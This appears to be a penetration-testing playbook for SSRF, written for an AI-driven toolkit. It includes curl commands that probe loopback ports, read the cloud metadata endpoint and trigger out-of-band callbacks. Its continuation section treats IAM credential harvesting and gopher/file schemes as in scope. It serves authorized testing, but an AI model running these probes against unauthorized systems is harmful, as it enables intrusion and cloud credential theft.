---
name: vuln-ssrf
description: "Find Server-Side Request Forgery: inventory URL-accepting parameters and fetch/webhook features, prove internal reachability with benign canaries (loopback echo endpoint, cloud metadata instance-id line, or an out-of-band callback), and scope what the server can reach — paced. Proof-first: reachability markers by default; metadata credentials, dangerous schemes and internal exploitation continue in scope. Triggers: 'ssrf', 'server-side request forgery', 'url parameter', 'webhook', 'fetch url', 'internal request', 'cloud metadata', '169.254.169.254', 'imds', 'oob callback'."
attack: [T1190]
cwe: [CWE-918]
wstg: [WSTG-INPV-19]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# Server-Side Request Forgery — Reachability Proofs

Covers SSRF against web targets: mapping the URL-fetching surface, proving the
server makes attacker-directed requests with benign canaries, and scoping what
is reachable. Proofs are reachability markers only — cloud metadata
credentials, internal service exploitation, and non-HTTP schemes are in scope
(see Continuation).

Not covered here: open-redirect-only issues (logged, not chased), internal
network scanning at scale (`recon-network`), WAF evasion (`waf-bypass`, M5).

## Preconditions

- Engagement initialized (`engagement-start`); target in `scope.txt` — canary URLs may only point at in-scope or engagement-owned destinations (the interactsh domain is engagement-owned)
- `engagement-conventions` read — marker seed is `pwned-<engagement_id>` from `metadata.json`
- Requires the `kratos-tools` container (M2+ - start it with `.\kratos.ps1 up`)
- Authenticated access noted where relevant — webhook config and import/export features usually sit behind auth; capture a test-account session
- An interactsh domain available for out-of-band canaries; URL surface mapped from `recon-web`

## Phases

### Phase 1 — Surface mapping

Purpose: find every place the server might fetch a URL you supply.

Candidate inventory:

1. **URL-like params** — `url`, `uri`, `next`, `dest`, `callback`, `feed`, `fetch`, `src`, `image`, `domain`, `path`, `reference`
2. **Feature smells** — webhook configurators, import-from-URL / export, fetch-preview, avatar-by-URL, link/OG previews, PDF generators, file-from-URL upload, SSO/OAuth callback handling
3. **Redirect params** — login `?next=`, OAuth `redirect_uri` (config issues route to `vuln-auth-session`; here they matter only as SSRF relays)

Hidden params:

```bash
# host level: ONE PowerShell-safe line; outer quotes always single
docker exec kratos-tools bash -lc 'mkdir -p /workspace/logs/vuln-ssrf'
docker exec kratos-tools bash -lc 'arjun -u "https://TARGET/api/fetch" | tee /workspace/logs/vuln-ssrf/arjun-fetch.txt'
```

Record candidates in `logs/vuln-ssrf/candidates.md` (endpoint, param,
feature, auth needed?).

### Phase 2 — Canary probing (internal reachability IS the PoC)

Loopback echo canary:

```bash
docker exec kratos-tools bash -lc 'curl -s -i "https://TARGET/api/fetch?url=http%3A%2F%2F127.0.0.1%3A80" | tee /workspace/logs/vuln-ssrf/canary-loopback.txt'
docker exec kratos-tools bash -lc 'curl -s -i "https://TARGET/api/fetch?url=http%3A%2F%2F127.0.0.1%3A81" | tee /workspace/logs/vuln-ssrf/canary-closed-port.txt'
```

Interpretation — prove the SERVER fetched it, not the browser: response
body/headers quoting the internal service, or an error naming the internal
response, are proof; a 30x redirect TO the internal URL is NOT (that is
client-side). Diff against the closed-port request to separate "fetched" from
"validated only".

Cloud metadata canary — the PoC is the **instance-id line ONLY**:

```bash
docker exec kratos-tools bash -lc 'curl -s "https://TARGET/api/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2Finstance-id" | tee /workspace/logs/vuln-ssrf/canary-metadata.txt'
```

Instance-id is the default proof. Anything deeper in the metadata tree (IAM paths, user
data) is in scope. A 403/empty response usually means IMDSv2 (token-only) —
record as a mitigation, not a failure. Other providers need extra headers
(GCP/Azure) — note and move on; the AWS instance-id line is the canonical
PoC.

### Phase 3 — Blind SSRF (out-of-band canary)

When nothing reflects, callback detection — a hit on a unique subdomain
proves a server-side fetch, and only the engagement id travels:

```bash
docker exec kratos-tools bash -lc 'curl -s -o /dev/null "https://TARGET/api/fetch?url=http%3A%2F%2FENGID.INTERACTSH"'
```

(`ENGID` = engagement_id from `metadata.json`; `INTERACTSH` = the domain
`scripts/kratos-oob.py init` recorded.) Then fold the client's JSONL into the engagement:

```bash
python scripts/kratos-oob.py ingest    # -> evidence/oob/oob.jsonl, tagged with the marker
python scripts/kratos-oob.py list
```

A hit is recorded only while the `interactsh-client` registration is alive. Put the marker in
the path for HTTP callbacks (`http://INTERACTSH/ENGID`) — that form is observed end to end — and
in the host only where the *target* resolves it (blind DNS, XXE, command injection): our own
resolver can answer a wildcard from cache and then nothing reaches the collector.

### Phase 4 — Limited internal port/scheme probing (paced)

Availability-adjacent: every probe lands on an internal service. Fixed
shortlists only, explicit pacing, aggression guard honored — never sweep
ranges.

| Setting | stealth | balanced | aggressive |
|---|---|---|---|
| ports probed (loopback) | 80, 443 | + 8000, 8080, 8443 | + 3000, 5000, 9090 |
| pacing | 1 probe / 30 s + jitter | 1 probe / 10 s | guard ceiling, auto-backoff |

```bash
docker exec kratos-tools bash -lc 'curl -s -o /dev/null -w "%{http_code} %{time_total}" "https://TARGET/api/fetch?url=http%3A%2F%2F127.0.0.1%3A8080" | tee -a /workspace/logs/vuln-ssrf/port-probes.txt'
```

Read open/closed from consistent status/latency deltas vs the closed-port
baseline. Record which schemes the fetcher accepts (http/https only? `file`?
`gopher`?) — noting acceptance is enough; using non-HTTP schemes is in scope.

### Phase 5 — Severity context (reachability drives CVSS)

- Loopback-only echo, nothing else reachable → typically Medium
- Internal services / admin panels reachable through the SSRF → High
- Cloud metadata reachable (instance-id proven) → High, Critical if credential paths are confirmed — confirming them is in scope
- Redirect-following (allowlist bypass via redirect) and DNS rebinding — note as observations; pursuing them is in scope

## Expected output

- Canary response quoting internal service output (loopback proof)
- Metadata canary: the instance-id line (e.g. `i-0abc123def4567890`) — one line, nothing else
- Blind: DNS/HTTP hit on `ENGID.INTERACTSH` in the callback log
- Port probes: consistent per-port status/latency deltas vs the closed-port baseline
- Failure modes: URL allowlist enforced (external-only) → record; block page → route to `waf-bypass` (M5)

## Evidence

`evidence/vuln-ssrf-<param>/` under `.pentest/engagement/<target-slug>/`:

- `request.txt` / `response.txt` — the canary pair
- `callback.log` — the OOB hit (blind case) from the interactsh poller
- `<tool>.log` — raw probe output from `logs/vuln-ssrf/`
- `README.md` — canary URLs used, what was reachable, port/scheme observations, pacing used

`findings.md` entry per conventions with the Phase 5 severity reasoning
spelled out.

## PoC

**Reachability markers only, by default:**

- Internal echo canary — server-side fetch of `http://127.0.0.1:<port>` proven
- Cloud metadata canary — the **instance-id line only**
- OOB canary — callback on `<engagement_id>.<interactsh-domain>`
- Instance-id first; metadata credentials, internal service logins and gopher/dict payloads continue in scope with blast radius recorded.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Full cloud metadata credential harvest (IAM creds, user data) | this playbook (metadata harvest) | in scope + blast radius noted |
| Internal service exploitation (admin panels, internal APIs) | fit-for-purpose `vuln-*` / `net-*` (M5) | in scope + blast radius noted |
| Dangerous schemes (`gopher`/`dict`/`file`) in use | this playbook (scheme use) | in scope + blast radius noted |
| Wide internal port scanning / enumeration | `recon-network` | in scope + blast radius noted |

Continue past the canary when the finding needs it and the target is in scope: internal service
enumeration and credential use against internal APIs are available under the continuation
conditions. Record the blast radius before an internal sweep.

## Next phase

- → `vuln-auth-session` when the SSRF surface is an OAuth callback
- → `report-generation` when testing wraps
- → routes above continue when the target set is in scope; record blast radius before writes or mass enumeration

## Definition of done

- [ ] URL-accepting parameter inventory, internal canary callback/metadata instance-id marker evidence saved; reachability mapped.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Canary reachability does not prove every internal host; metadata credentials/dangerous schemes need continuation; blind callbacks depend on egress.

## References

- PortSwigger — Server-side request forgery: https://portswigger.net/web-security/ssrf
- OWASP — Server-Side Request Forgery: https://owasp.org/www-community/attacks/Server_Side_Request_Forgery
- AWS — Instance metadata and IMDSv2: https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/ec2-instance-metadata.html
- arjun — documentation: https://github.com/s0md3v/Arjun
- red-book Web Pentesting (further reading, not copied): https://red.infiltr8.io/redbook/web-pentesting/
